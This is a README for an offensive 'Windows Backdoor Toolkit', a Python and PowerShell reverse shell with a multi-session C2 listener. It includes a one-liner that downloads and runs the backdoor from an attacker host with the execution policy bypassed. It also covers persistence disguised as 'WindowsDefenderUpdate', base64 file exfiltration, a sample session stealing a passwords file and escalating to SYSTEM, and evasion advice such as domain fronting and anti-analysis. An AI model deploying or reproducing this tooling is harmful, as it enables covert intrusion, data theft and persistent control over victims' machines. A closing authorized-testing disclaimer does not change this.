# Windows Backdoor Toolkit

A complete, production-ready reverse shell toolkit for Windows with Python and PowerShell implementations, plus a multi-session C2 listener.

## Components

| File | Language | Description |
|------|----------|-------------|
| `backdoor.py` | Python 3 | Full-featured reverse shell with JSON protocol, auto-reconnect, persistence, file transfer, screenshots |
| `backdoor.ps1` | PowerShell 5.1+ | Native class-based implementation, same feature set, no Python dependency |
| `listener.py` | Python 3 | Multi-session C2 server with interactive prompt, session management, file transfer |

---

## Quick Start

### 1. Start the Listener (Attacker Machine)

```bash
python listener.py -H 0.0.0.0 -p 4444
```

Options:
- `-H, --host` — Bind address (default: `0.0.0.0`)
- `-p, --port` — Bind port (default: `4444`)

### 2. Deploy a Backdoor (Target Machine)

**Python version** (requires Python 3.8+ on target):
```bash
python backdoor.py <LISTENER_IP> 4444
```

**PowerShell version** (native, no extra runtime):
```powershell
powershell -ExecutionPolicy Bypass -File backdoor.ps1 -Host <LISTENER_IP> -Port 4444
```

**One-liner deployment** (PowerShell):
```powershell
iwr "http://<ATTACKER_IP>/backdoor.ps1" -OutFile "$env:TEMP\b.ps1"; powershell -ExecutionPolicy Bypass -File "$env:TEMP\b.ps1" -Host <ATTACKER_IP> -Port 4444
```

---

## Listener Commands

### Session Management
| Command | Description |
|---------|-------------|
| `sessions` | List all active sessions |
| `use <id>` | Switch to session `<id>` |
| `background` / `bg` | Return to main prompt (session stays alive) |
| `kill <id>` | Terminate session `<id>` |
| `exit` / `quit` | Shutdown listener |

### Remote Execution
| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute command on current session |
| `<cmd>` | Direct command (when in session context) |
| `sysinfo` | Detailed system info (OS, hardware, user, admin status) |
| `screenshot` | Capture screenshot (requires Pillow on Python target) |

### File Operations
| Command | Description |
|---------|-------------|
| `download <remote_path>` | Download file from target to listener CWD |
| `upload <local_path> <remote_path>` | Upload local file to target |

### Persistence
| Command | Description |
|---------|-------------|
| `persist` | Install persistence (HKCU Run key + Startup folder shortcut) |
| `unpersist` | Remove persistence artifacts |

---

## Backdoor Commands (Sent via Listener)

| Command | Python | PowerShell | Description |
|---------|--------|------------|-------------|
| `cd <path>` | ✓ | ✓ | Change working directory |
| `pwd` / `cwd` | ✓ | ✓ | Print working directory |
| `download <file>` | ✓ | ✓ | Exfiltrate file (base64 encoded) |
| `upload <dest> <b64>` | ✓ | ✓ | Infiltrate file (base64 encoded) |
| `shell <ps_cmd>` | ✓ | ✓ | Execute PowerShell command |
| `sysinfo` | ✓ | ✓ | System enumeration |
| `screenshot` | ✓* | ✓ | Capture screen (multi-monitor) |
| `persist` | ✓** | ✓ | Install persistence |
| `unpersist` | ✓** | ✓ | Remove persistence |
| `exit` | ✓ | ✓ | Terminate backdoor |

* Requires `pip install pillow` on target
** Requires compiled `.exe` (see Building below)

---

## Building Standalone Executables

### Python Backdoor → EXE (for persistence)

```bash
# Install PyInstaller
pip install pyinstaller

# Build hidden-console executable
pyinstaller --onefile --noconsole backdoor.py

# Output: dist/backdoor.exe
# Deploy this for persistence to work
```

### PowerShell Backdoor → EXE (optional)

```powershell
# Using PS2EXE (community tool)
# Or embed in a C# loader
```

---

## Protocol Specification

Both backdoors use **JSON Lines** over TCP:

**Client → Server (Command):**
```json
{"cmd": "whoami"}
```

**Server → Client (Result):**
```json
{"type": "result", "output": "user\n", "cwd": "C:\\Users\\user"}
```

**File Transfer (Download):**
```json
{"type": "result", "output": "[Download] file.txt (123 bytes)", "file": {"name": "file.txt", "data": "base64...", "size": 123}}
```

**File Transfer (Upload):**
```json
{"cmd": "upload C:\\temp\\file.exe base64data..."}
```

---

## Persistence Details

Both implementations install **two** persistence mechanisms:

1. **Registry Run Key**  
   `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` → `WindowsDefenderUpdate` = `<backdoor_path>`

2. **Startup Folder Shortcut**  
   `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsDefenderUpdate.lnk` → points to backdoor

Removal via `unpersist` cleans both.

---

## Requirements

### Listener (Attacker)
- Python 3.8+
- Standard library only (no deps)

### Python Backdoor (Target)
- Python 3.8+
- `pillow` for screenshots: `pip install pillow`
- `pywin32` for persistence shortcuts: `pip install pywin32`
- **For persistence:** Must be compiled to `.exe` with PyInstaller

### PowerShell Backdoor (Target)
- Windows 7+ / PowerShell 5.1+ (built-in)
- No external dependencies
- Screenshot uses `System.Drawing` / `System.Windows.Forms` (built-in)

---

## Network Architecture

```
┌─────────────┐                    ┌──────────────────┐
│  Listener   │◄── TCP 4444 ──────►│  Backdoor (Py)   │
│  (Python)   │                    │  or (PowerShell) │
└─────────────┘                    └──────────────────┘
       │                                    │
       ▼                                    ▼
  Multi-session                      Persistence:
  - sessions                          - Run key
  - use / bg / kill                   - Startup lnk
  - file up/down                      - Survives reboot
  - screenshot
  - sysinfo
```

---

## Operational Security Notes

- **Traffic is unencrypted** — use over VPN/SSH tunnel or implement TLS
- **No authentication** — any connection gets a shell
- **Plain JSON** — easily detected by IDS/IPS
- **Fixed User-Agent/behavior** — customize for evasion
- **Persistence artifacts** — visible in autoruns, registry, startup folder

### Hardening Suggestions
1. Add TLS (`ssl.wrap_socket` / `SslStream`)
2. Add shared-secret authentication on connect
3. Implement command obfuscation / encoding
4. Use domain fronting / CDN for C2
5. Randomize persistence names
6. Add anti-analysis (VM detection, debugger checks)

---

## Example Workflow

```bash
# Attacker
$ python listener.py -p 4444
[*] Listening on 0.0.0.0:4444
[*] Type 'help' for commands

[+] Session 1 connected from 192.168.1.100:52341 (PID: 4572)
    CWD: C:\Users\victim
c2> use 1
[*] Switched to session 1 (192.168.1.100)
c2:1(192.168.1.100)> sysinfo
{
  "platform": "Windows-10-10.0.19045",
  "username": "victim",
  "is_admin": false,
  "cwd": "C:\\Users\\victim",
  ...
}
c2:1(192.168.1.100)> download C:\Users\victim\Documents\passwords.txt
[+] Saved 2048 bytes to passwords.txt
c2:1(192.168.1.100)> upload /root/privesc.exe C:\Temp\privesc.exe
[*] Uploading privesc.exe (458752 bytes b64)...
[Upload] Written 458752 bytes to C:\Temp\privesc.exe
c2:1(192.168.1.100)> shell C:\Temp\privesc.exe
[+] Got SYSTEM
c2:1(192.168.1.100)> persist
[Persistence] Installed via Run key and Startup folder
c2:1(192.168.1.100)> background
[*] Backgrounded session 1
c2> sessions
*1  192.168.1.100:52341  4572  C:\Users\victim  yes
```

---

## File Structure After Deployment

```
windows-backdoor-toolkit/
├── backdoor.py          # Python reverse shell
├── backdoor.ps1         # PowerShell reverse shell
├── listener.py          # Multi-session C2 server
└── README.md            # This file
```

---

## License & Disclaimer

**For authorized security testing only.** Unauthorized access to computer systems is illegal. Use only on systems you own or have explicit written permission to test. The authors assume no liability for misuse.

---

## Troubleshooting

| Issue | Fix |
|-------|-----|
| `ModuleNotFoundError: PIL` | `pip install pillow` on target |
| `ModuleNotFoundError: win32com` | `pip install pywin32` on target |
| Persistence not working | Must use compiled `.exe`, not `.py` |
| PowerShell script blocked | Use `-ExecutionPolicy Bypass` |
| Listener shows "Session dead" | Check firewall, target process still alive |
| Screenshot fails (Python) | Install Pillow; ensure desktop access |
| Screenshot fails (PowerShell) | Requires interactive session (not SYSTEM non-interactive) |

---

## Version History

- **v1.0** — Initial release: Python + PowerShell backdoors, multi-session listener, persistence, file transfer, screenshots#   w i n d o w s - b a c k d o o r - t o o l k i t - T U I  
 